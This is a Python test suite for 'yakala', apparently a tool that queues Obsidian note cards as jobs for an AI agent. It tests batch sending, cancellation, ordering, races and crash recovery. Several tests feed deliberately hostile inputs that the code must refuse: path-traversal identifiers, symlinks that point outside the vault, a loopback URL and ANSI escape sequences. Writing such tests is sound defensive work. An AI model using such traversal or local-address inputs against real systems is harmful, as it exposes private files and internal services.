            self.assertEqual((card['path'].parent / (name + '.md')).read_bytes(), content)

    def test_linked_card_is_refused_before_reading_its_target(self):
        _, card = self.card()
        outside = Path(self.tmp.name) / 'outside.md'
        outside.write_text('PRIVATE OUTSIDE', encoding='utf-8')
        card['path'].unlink()
        fixtures.link_or_skip(self, card['path'], outside)
        with self.assertRaisesRegex(ValueError, 'sembolik bag'):
            self.bulk()
        self.assertEqual(outside.read_text(encoding='utf-8'), 'PRIVATE OUTSIDE')
        self.assertFalse(self.state.exists())

    def test_a_missing_or_renamed_card_blocks_submission_only_while_its_job_is_live(self):
        self.configure()
        _, job, old = self.queued()
        old['path'].rename(old['path'].with_name('renamed.md'))
        _, card = self.card(text='Yeni kaynak')
        self.assertFalse(self.bulk()['gonderilebilir'])
        with self.assertRaises(ValueError):
            self.submit()
        self.save_job(job, state='completed', result_summary='Done.', card_reconcile=True)
        self.assertEqual(self.bulk()['kayit_sorunlari'], [])
        self.assertEqual([m['card_id'] for m in self.members(self.submit())], [card['id']])

class BatchSelectedSourceTest(fixtures.SelectedSources, BatchFiles):
    def started_job(self, card):
        return self.start_tools(self.members(self.submit())[0])

    def test_bad_or_oversized_second_member_blocks_the_whole_send(self):
        last = self.selected_card()
        _, first = self.card(text='First valid source')
        self.mutate_card(first, yakalandi='2026-01-01T00:00:00+00:00')
        self.mutate_card(last, yakalandi='2026-01-02T00:00:00+00:00')
        for values in [*self.invalid, self.oversized]:
            with self.subTest(kind=type(values).__name__, size=len(values)):
                self.select(last, values)
                before = snapshot(self.vault)
                request = '🙂' * yakala.AGENT_MAX_REQUEST if values == self.oversized else 'Incele.'
                valid, invalid = self.bulk(request=request)['kartlar']
                self.assertFalse(valid['hata'])
                self.assertTrue(invalid['hata'])
                self.assertEqual(snapshot(self.vault), before)
                self.rejected(request=request)

    def test_block_list_extra_links_are_sent_and_a_local_one_is_still_refused(self):
        self.configure()
        rows = {}
        for name, item in (('acik', 'https://example.org/kaynak'), ('yerel', 'http://127.0.0.1/ic')):
            saved = yakala.capture(self.vault, url='https://example.com/' + name, why='Incele.', state=self.state)
            path = self.vault / saved['path']
            # Obsidian saves a list property as `- item` lines.
            path.write_text(path.read_text(encoding='utf-8').replace('\n---\n', '\nek_urller:\n  - ' + item + '\n---\n', 1),
                            encoding='utf-8')
            rows[name] = saved['id']
        preview = {row['id']: row['hata'] for row in self.bulk()['kartlar']}
        self.assertEqual(preview[rows['acik']], '')
        self.assertIn('yerel IP', preview[rows['yerel']])
        result = self.submit(ids=[rows['acik']])
        self.assertEqual(self.members(result)[0]['extra_urls'], ['https://example.org/kaynak'])
        path = yakala.find_card(self.vault, rows['acik'], self.state)['path']
        self.assertIn('ek_urller:\n  - https://example.org/kaynak\n', path.read_text(encoding='utf-8'))
        with self.assertRaisesRegex(ValueError, 'yerel IP'):
            yakala.enqueue_agent(self.vault, self.state, rows['yerel'], 'Incele.')

class BatchQueueTest(BatchFiles):
    def second_card_write_fails(self, error):
        return patch.object(yakala, 'write_card', wraps=yakala.write_card, side_effect=[DEFAULT, error])

    def test_manifest_every_job_and_card_are_durable_before_one_wakeup(self):
        self.pending_cards()

        def inspect(vault, state):
            path, = (yakala._agent_root(state) / 'batches').glob('*.json')
            batch = yakala._agent_batch_load(vault, state, path.stem)
            self.assertEqual(batch['state'], 'submitted')
            for item in batch['items']:
                job = yakala._agent_batch_member(vault, state, batch, item)
                self.assertEqual(job['state'], 'queued')
                self.assertEqual(yakala.find_card(vault, item['card_id'], state)['meta']['ajan_isi'], job['id'])
                self.assertEqual(job['config']['ag'], 'kisitli')
                self.assertEqual(job['request'], item['request'])
                self.assertFalse(any('music' in key or 'consent' in key for key in job))

        self.spawned.side_effect = inspect
        result = self.submit(request='Bu videodaki muzigi bul ve indir.')
        self.spawned.assert_called_once_with(self.vault, self.state)
        self.assertEqual(result['sayilar']['queued'], 2)
        self.assertFalse(result['bitti'] or result['hepsi_basarili'])

    def test_capacity_missing_id_and_missing_reason_are_all_or_nothing(self):
        card, = self.pending_cards(1, max_queue=1)
        self.rejected(ids=[card['id'], 'does-not-exist'])
        self.card(text='Missing instruction', why='')
        self.rejected()
        self.configure(max_queue=4)
        preview = self.bulk(request=None, use_why=True)
        self.assertFalse(preview['gonderilebilir'])
        self.assertTrue(any(row['hata'] for row in preview['kartlar']))
        self.rejected(request=None, use_why=True)
        self.assertTrue(self.bulk()['gonderilebilir'])

    def test_only_pending_cards_are_eligible_and_repeated_send_does_not_duplicate(self):
        pending, = self.pending_cards(1)
        for status in ('cikarildi', 'islendi', 'hata', 'onay-bekliyor', 'ajanda'):
            _, card = self.card(text='Other status ' + status)
            self.mutate_card(card, durum=status)
            with self.assertRaisesRegex(ValueError, 'yalniz bekliyor'):
                self.bulk(ids=[card['id']])
        result = self.submit()
        self.assertEqual([row['id'] for row in result['kartlar']], [pending['id']])
        self.assertEqual(self.submit()['status'], 'toplu_bos')
        self.assertEqual(len(yakala._agent_jobs(self.vault, self.state)), 1)
        self.spawned.assert_called_once()

    def test_active_ownership_survives_manual_pending_reset_and_id_aliases(self):
        card, = self.pending_cards(1)
        first = yakala.enqueue_agent(self.vault, self.state, card['id'] + '.md', 'Original request.')
        self.mutate_card(card, durum='bekliyor')  # an unrelated editor does not release a live job
        with self.assertRaisesRegex(ValueError, 'zaten sirada'):
            yakala.enqueue_agent(self.vault, self.state, card['id'] + '.md', 'Duplicate request.')
        self.assertEqual(self.submit()['atlanan'][0]['id'], card['id'])
        self.assertEqual([job['id'] for job in yakala._agent_jobs(self.vault, self.state)], [first['job_id']])

    def test_fifo_clock_rollback_keeps_existing_then_selected_then_later_single_order(self):
        self.configure()
        _, earlier, _ = self.queued(text='Old queue entry')
        for day in (1, 2):
            _, selected = self.card(text=f'Selected {day}')
            self.mutate_card(selected, yakalandi=f'2026-01-0{day}T00:00:00+00:00')
        with patch('time.time_ns', return_value=1):
            bulk = self.submit()
            single, _, _ = self.queued(text='Later single source')
        expected = [earlier['id'], *[row['job_id'] for row in bulk['kartlar']], single['job_id']]
        jobs = yakala._agent_jobs(self.vault, self.state)
        self.assertEqual([job['id'] for job in jobs], expected)
        self.assertTrue(all(left['created_ns'] < right['created_ns'] for left, right in zip(jobs, jobs[1:])))

    def test_single_sender_rereads_off_switch_after_acquiring_queue_lock(self):
        card, = self.pending_cards(1)
        on = yakala.agent_settings(self.vault, self.state)
        with patch.object(yakala, 'agent_settings', side_effect=[on, dict(on, client='kapali')]), self.assertRaises(ValueError):
            yakala.enqueue_agent(self.vault, self.state, card['id'], 'Do not start after off.')
        self.no_submissions()

    def race(self, batch_id, single_id):
        barrier = threading.Barrier(2)

        def sender(batch):
            barrier.wait(timeout=5)
            try:
                return (self.submit(ids=[batch_id]) if batch else
                        yakala.enqueue_agent(self.vault, self.state, single_id, 'Single request.'))
            except ValueError:
                return None

        with ThreadPoolExecutor(2) as pool:
            self.assertEqual(sum(map(bool, pool.map(sender, (False, True), timeout=10))), 1)
        self.assertEqual(len(yakala._agent_jobs(self.vault, self.state)), 1)

    def test_concurrent_single_and_bulk_senders_share_capacity_lock(self):
        first, second = self.pending_cards(max_queue=1)
        self.race(second['id'], first['id'])
        self.assertEqual(yakala.pending(self.vault, self.state), 1)

    def test_spawn_failure_preserves_all_queued_jobs_for_explicit_wakeup(self):
        self.pending_cards()
        self.spawned.side_effect = OSError('launcher unavailable')
        result = self.submit()
        self.assertIn('ajan-devam', result['worker_error'])
        self.assertEqual(result['sayilar']['queued'], 2)
        self.assertEqual(result['sayilar']['failed'], 0)
        self.assertEqual(yakala.pending(self.vault, self.state), 0)

    def test_alias_cannot_duplicate_a_job_even_with_free_capacity(self):
        card, = self.pending_cards(1, max_queue=32)
        self.race(card['id'], card['id'] + '.md')
        self.spawned.assert_called_once()

    def test_largest_valid_batch_with_json_escaping_remains_readable_and_bound_to_requests(self):
        self.pending_cards(32, max_queue=32)
        request = '\x01' * yakala.AGENT_MAX_REQUEST  # each character expands to six JSON bytes
        result = self.submit(request=request, limit=32)
        self.assertEqual(result['sayilar']['queued'], 32)
        self.assertTrue(all(job['request'] == request for job in self.members(result)))
        self.spawned.assert_called_once()

    def test_partial_card_write_keeps_manifest_and_never_resubmits_the_selection(self):
        originals = self.pending_cards(3)
        with self.second_card_write_fails(OSError('full disk')):
            result = self.submit()
        self.assertEqual(result['gonderim_durumu'], 'interrupted')
        self.assertEqual([result['sayilar'][key] for key in ('queued', 'preparing', 'kayit_yok')], [1, 1, 1])
        self.spawned.assert_not_called()
        self.assertEqual(self.run_worker(), [result['kartlar'][0]['job_id']])
        self.assertEqual([yakala.read_card(c['path'])[0]['durum'] for c in originals[1:]], ['bekliyor'] * 2)
        self.assertFalse(yakala.agent_batch_status(self.vault, self.state, result['batch_id'])['bitti'])

    def test_later_card_is_rechecked_after_intent_and_previous_member_publication(self):
        first, second = self.pending_cards()
        self.mutate_card(first, yakalandi='2026-01-01T00:00:00+00:00')
        self.mutate_card(second, yakalandi='2026-01-02T00:00:00+00:00')
        publish = yakala._agent_json
        edited = None

        def concurrent_edit(path, payload):
            nonlocal edited
            publish(path, payload)
            if path.name == 'job.json' and payload['card_id'] == first['id'] and payload['state'] == 'queued':
                path, = (yakala._agent_root(self.state) / 'batches').glob('*.json')
                intent = yakala._agent_batch_load(self.vault, self.state, path.stem)
                self.assertEqual(intent['state'], 'preparing')
                self.assertEqual([item['card_id'] for item in intent['items']], [first['id'], second['id']])
                self.mutate_card(second, ek_urller=['https://example.org/late-edit'])
                edited = second['path'].read_bytes()

        with patch.object(yakala, '_agent_json', side_effect=concurrent_edit):
            result = self.submit()
        self.assertEqual((result['status'], result['sayilar']['kayit_yok']), ('toplu_kismi', 1))
        self.assertEqual(len(yakala._agent_jobs(self.vault, self.state)), 1)
        self.assertEqual(second['path'].read_bytes(), edited)
        self.assertIn('Kart gonderim sirasinda degisti', result['submission_error'])
        self.spawned.assert_not_called()

    def test_hard_crash_keeps_initial_manifest_with_all_intended_identities(self):
        self.pending_cards()
        with self.second_card_write_fails(KeyboardInterrupt('simulated sender death')), \
                self.assertRaises(KeyboardInterrupt):
            self.submit()
        path, = (yakala._agent_root(self.state) / 'batches').glob('*.json')
        result = yakala.agent_batch_status(self.vault, self.state, path.stem)
        self.assertEqual((result['gonderim_durumu'], result['secilen']), ('preparing', 2))
        self.assertEqual((result['sayilar']['queued'], result['sayilar']['preparing']), (1, 1))
        self.spawned.assert_not_called()

class BatchCancelTest(BatchFiles):
    def prepared(self, count=2):
        originals = self.pending_cards(count)
        return self.submit(), originals

    def cancel(self, result):
        return yakala.cancel_agent_batch(self.vault, self.state, result['batch_id'])

    def test_cancel_queued_members_restores_pending_and_keeps_user_edits(self):
        result, originals = self.prepared()
        self.mutate_card(originals[0], custom_field='New user field')
        write = yakala.write_card

        def check_intent(path, meta, body):
            job = yakala._agent_load_job(self.vault, self.state, yakala.read_card(path)[0]['ajan_isi'])
            self.assertEqual((job['state'], job['card_reconcile']), ('cancelled', True))
            return write(path, meta, body)
        with patch.object(yakala, 'write_card', side_effect=check_intent):
            returned = self.cancel(result)
        self.assertEqual((returned['sayilar']['cancelled'], returned['kart_uzlastirma_bekleyen']), (2, 0))
        self.assertEqual((returned['bitti'], returned['hepsi_basarili']), (True, False))
        self.assertEqual(yakala.pending(self.vault, self.state), 2)
        for original in originals:
            meta, body = yakala.read_card(original['path'])
            self.assertEqual((body, meta['ajan_asama']), (original['body'], 'iptal'))
        self.assertEqual(yakala.read_card(originals[0]['path'])[0]['custom_field'], 'New user field')
        before = snapshot(self.vault)
        self.assertEqual(self.cancel(result)['iptal_edilen'], [])
        self.assertEqual(snapshot(self.vault), before)
        self.assertEqual(self.run_worker(), [])

    def test_repeated_cancel_does_not_rewrite_finished_or_reassigned_cards(self):
        result, (finished, reassigned) = self.prepared()
        old = self.members(result)
        with self.reconcile_flag_stays():
            self.assertEqual(self.cancel(result)['kart_uzlastirma_bekleyen'], 2)
        self.assertEqual(yakala.pending(self.vault, self.state), 2)
        yakala.finish(self.vault, finished['id'], state=self.state)
        new = yakala.enqueue_agent(self.vault, self.state, reassigned['id'], 'Yeni istek.')
        before = snapshot(self.vault)
        again = self.cancel(result)
        self.assertTrue(again['bitti'])
        self.assertEqual((again['kart_uzlastirma_bekleyen'], again['korunan']), (0, []))
        self.assertEqual(snapshot(self.vault), before)
        self.assertEqual(yakala.read_card(finished['path'])[0]['durum'], 'islendi')
        self.assertEqual(yakala.read_card(reassigned['path'])[0]['ajan_isi'], new['job_id'])
        for job in old:
            self.assertFalse(yakala._agent_load_job(self.vault, self.state, job['id']).get('card_reconcile'))

    def test_worker_reconciles_only_after_an_unreadable_header_is_restored(self):
        result, (card,) = self.prepared(1)
        job, = self.members(result)
        with patch.object(yakala, '_agent_update_card', side_effect=OSError('locked')):
            first = self.cancel(result)
        self.assertEqual((first['sayilar']['cancelled'], first['kart_uzlastirma_bekleyen'], first['bitti']), (1, 1, False))
        path = card['path']
        self.assertEqual(yakala.read_card(path)[0]['durum'], 'ajanda')
        whole = path.read_bytes()
        path.write_bytes(whole.split(b'\n---', 1)[0] + b'\n')
        self.assertEqual(self.cancel(result)['kart_uzlastirma_bekleyen'], 1)
        self.assertTrue(yakala._agent_load_job(self.vault, self.state, job['id'])['card_reconcile'])
        path.write_bytes(whole)
        self.assertEqual(self.run_worker(), [])
        final = yakala.agent_batch_status(self.vault, self.state, result['batch_id'])
        self.assertEqual((final['bitti'], final['kart_uzlastirma_bekleyen']), (True, 0))
        self.assertEqual(yakala.pending(self.vault, self.state), 1)

    def test_cancel_preserves_active_and_terminal_jobs_other_owners_and_execution_evidence(self):
        result, originals = self.prepared(8)
        jobs = self.members(result)
        self.save_job(jobs[0], state='running')
        for job, status in zip(jobs[1:4], ('completed', 'failed', 'approval_required')):
            yakala._agent_end(self.vault, self.state, job, status, 'Existing result must stay.')
        output = originals[1]['path'].parent / 'An-existing-result.md'
        output.write_text('Completed user result', encoding='utf-8')
        self.mutate_card(originals[4], ajan_isi='baska-is')
        self.mutate_card(originals[5], ajan_isi=str(uuid.uuid4()), durum='islendi')
        evidence = self.job_dir(jobs[6]) / 'result.json'
        evidence.write_text('Evidence is retained', encoding='utf-8')
        before = [c['path'].read_bytes() for c in originals[:-1]]
        returned = self.cancel(result)
        self.assertEqual((returned['sayilar']['cancelled'], len(returned['korunan'])), (1, 7))
        self.assertEqual(before, [c['path'].read_bytes() for c in originals[:-1]])
        self.assertEqual(evidence.read_text(encoding='utf-8'), 'Evidence is retained')
        self.assertEqual(output.read_text(encoding='utf-8'), 'Completed user result')
        self.assertFalse(returned['bitti'])

    def test_worker_claim_wins_race_and_only_other_queued_members_are_cancelled(self):
        result, _ = self.prepared(2)
        started, finish = threading.Event(), threading.Event()

        def run(vault, state, job):
            started.set()
            self.assertTrue(finish.wait(10))
            yakala._agent_end(vault, state, job, 'approval_required', 'Test worker returned safely.')

        with patch.object(yakala, '_agent_run_job', side_effect=run) as ran, ThreadPoolExecutor(1) as pool:
            worker = pool.submit(yakala._agent_worker, self.vault, self.state)
            try:
                self.assertTrue(started.wait(10))
                counts = self.cancel(result)['sayilar']
                self.assertEqual((counts['running'], counts['cancelled']), (1, 1))
            finally:
                finish.set()
            self.assertEqual(worker.result(timeout=10), 0)
        self.assertEqual([call.args[2]['id'] for call in ran.call_args_list], [result['kartlar'][0]['job_id']])

    def test_bad_manifest_or_wrong_member_cannot_cancel_an_unrelated_job(self):
        result, _ = self.prepared()
        _, other, _ = self.queued(text='Unrelated single job')
        path = yakala._agent_batch_path(self.state, result['batch_id'])
        data = json.loads(path.read_text(encoding='utf-8'))
        before = snapshot(self.vault)
        item = data['items'][0]
        for value in ([], dict(data, vault=str(self.vault / 'wrong')), dict(data, items=[item, item]),
                      dict(data, items=[dict(item, card_path='../outside.md')])):
            path.write_text(json.dumps(value), encoding='utf-8')
            with self.assertRaises(ValueError):
                self.cancel(result)
            self.assertEqual(snapshot(self.vault), before)
        data['items'] = [dict(card_id=other['card_id'], card_path=other['card_path'], request=other['request'], job_id=other['id'])]
        yakala._agent_json(path, data)
        returned = self.cancel(result)
        self.assertEqual((returned['sayilar']['kayit_gecersiz'], returned['iptal_edilen']), (1, []))
        self.assertEqual(yakala._agent_load_job(self.vault, self.state, other['id'])['state'], 'queued')
        self.assertEqual(snapshot(self.vault), before)

    def test_manifest_symlink_and_path_traversal_are_refused(self):
        result, originals = self.prepared(1)
        for identifier in ('../../elsewhere', '', '/tmp/outside', '..\\outside'):
            with self.subTest(identifier=identifier), self.assertRaises(ValueError):
                yakala.cancel_agent_batch(self.vault, self.state, identifier)
        path = yakala._agent_batch_path(self.state, result['batch_id'])
        outside = Path(self.tmp.name) / 'external-manifest.json'
        outside.write_bytes(path.read_bytes())
        path.unlink()
        fixtures.link_or_skip(self, path, outside)
        with self.assertRaisesRegex(ValueError, 'sembolik bag'):
            self.cancel(result)
        self.assertEqual(yakala.find_card(self.vault, originals[0]['id'], self.state)['meta']['durum'], 'ajanda')

class BatchStatusAndCliTest(BatchFiles):
    def test_cli_preview_send_status_and_cancel_roundtrip_without_popup(self):
        self.configure()
        self.card(why='Do not print controls: \x1b[31m')
        args = ['ajan-toplu', '--neden', '--limit', '1', '--json']
        with self.assertRaisesRegex(ValueError, 'once onizleme'):
            self.cli(args + ['--gonder'])
        self.no_submissions()
        preview = self.cli(args)
        text = yakala.human(preview, 'ajan-toplu')
        self.assertIn('--gonder --plan ' + preview['plan'], text)
        self.assertNotIn('\x1b', text)
        submitted = self.cli(args + ['--gonder', '--plan', preview['plan']])
        self.assertEqual(submitted['status'], 'toplu_gonderildi')
        report = yakala.human(submitted, 'ajan-toplu')
        self.assertIn('[sirada]', report)
        self.assertIn('tum isler bitti: hayir', report)
        shown = self.cli(['ajan-toplu-durum', submitted['batch_id'], '--json'])
        self.assertEqual((shown['sayilar']['queued'], shown['bitti']), (1, False))
        cancelled = self.cli(['ajan-toplu-iptal', submitted['batch_id'], '--json'])
        self.assertEqual((cancelled['sayilar']['cancelled'], cancelled['bitti']), (1, True))
        self.spawned.assert_called_once()

    def test_cli_requires_exactly_one_request_source(self):
        for argv in (['ajan-toplu'], ['ajan-toplu', '--neden', '--istek', 'Conflicting sources']):
            with self.subTest(argv=argv), contextlib.redirect_stderr(io.StringIO()), self.assertRaises(SystemExit) as caught:
                yakala.main(argv, vault=self.vault, state=self.state)
            self.assertEqual(caught.exception.code, 2)
        self.no_submissions()

    def test_worker_receipt_boundary_and_real_finalize_produce_dynamic_summary(self):
        last = self.vault / 'Last-Session.md'
        last.write_text('# Last session\n\nExisting user context.\n', encoding='utf-8')
        self.pending_cards(last_session_path='Last-Session.md')
        result = self.submit()
        self.assertEqual(result['sayilar']['completed'], 0)
        self.assertFalse(result['bitti'])

        def receipt(vault, state, job, summary, refs):
            path = vault / ('receipt-' + job['id'] + '.md')
            path.write_text(summary + '\n' + '\n'.join(refs), encoding='utf-8')
            return path.relative_to(vault).as_posix()

        def run(vault, state, job):
            note = yakala._agent_write_note(vault, state, job, 'Kaynakli ozet', 'Yerel testin dogrulanabilir sonucu.')
            yakala._agent_complete(vault, state, job, 'completed', 'Kaynak incelendi.', notes=[note['path']])
            terminal, reason = yakala._agent_finalize(vault, state, job)
            yakala._agent_end(vault, state, job, terminal, reason)

        with patch.object(yakala, '_agent_run_job', side_effect=run), patch.object(yakala, '_agent_receipt', side_effect=receipt):
            self.assertEqual(yakala._agent_worker(self.vault, self.state), 0)
        final = yakala.agent_batch_status(self.vault, self.state, result['batch_id'])
        self.assertEqual((final['bitti'], final['hepsi_basarili'], final['sayilar']['completed']), (True, True, 2))
        for row in final['kartlar']:
            self.assertEqual(row['ozet'], 'Kaynak incelendi.')
            self.assertTrue((self.vault / row['sonuc']).is_file())
            self.assertTrue((self.vault / row['receipt']).is_file())
            job = yakala._agent_load_job(self.vault, self.state, row['job_id'])
            # The finalizer writes a short journal pointer; Last-Session stays untouched.
            self.assertIn('<!-- yakala-ajan:' + row['job_id'] + ' -->',
                          (self.vault / job['journal']).read_text(encoding='utf-8'))
        self.assertEqual(last.read_text(encoding='utf-8'), '# Last session\n\nExisting user context.\n')

    def test_missing_card_or_unverified_model_claim_is_not_success(self):
        first, _ = self.pending_cards()
        result = self.submit()
        _, job = self.members(result)
        first['path'].unlink()
        self.save_job(job, state='running')
        yakala._agent_complete(self.vault, self.state, job, 'completed', 'Model submitted an unverified claim.')
        shown = yakala.agent_batch_status(self.vault, self.state, result['batch_id'])
        self.assertFalse(shown['bitti'] or shown['hepsi_basarili'])
        self.assertEqual([shown['sayilar'][k] for k in ('completed', 'running', 'kayit_yok')], [0, 1, 1])

@unittest.skipIf(os.name == 'nt', 'Windows cannot create these file names, so the card cannot exist there.')
class BatchUnsupportedCardNameTest(BatchFiles):
    def test_bad_names_are_skipped_unless_explicitly_selected(self):
        self.configure()
        _, good = self.card(why='Bu kaynagi incele.')
        original = good['path'].read_bytes()
        bad = [good['path'].with_name(n) for n in ('Toplanti: notlar.md', 'nul.md', 'COM1.md')]
        for path in bad:
            path.write_bytes(original)
        preview = self.bulk()
        self.assertEqual([row['id'] for row in preview['kartlar']], [good['id']])
        skipped = {row['id']: row['neden'] for row in preview['atlanan']}
        for path in bad:
            self.assertIn('yeniden adlandir', skipped[path.stem])
            with self.assertRaisesRegex(ValueError, path.stem):
                self.bulk(ids=[path.name])
        result = self.cli(['ajan-toplu', good['id'], '--istek', 'Ozetle', '--json'])
        self.assertEqual([row['id'] for row in result['kartlar']], [good['id']])
        self.no_submissions()
        self.assertEqual([job['card_id'] for job in self.members(self.submit())], [good['id']])
        for path in bad:
            self.assertEqual(path.read_bytes(), original)

if __name__ == '__main__':
    unittest.main()
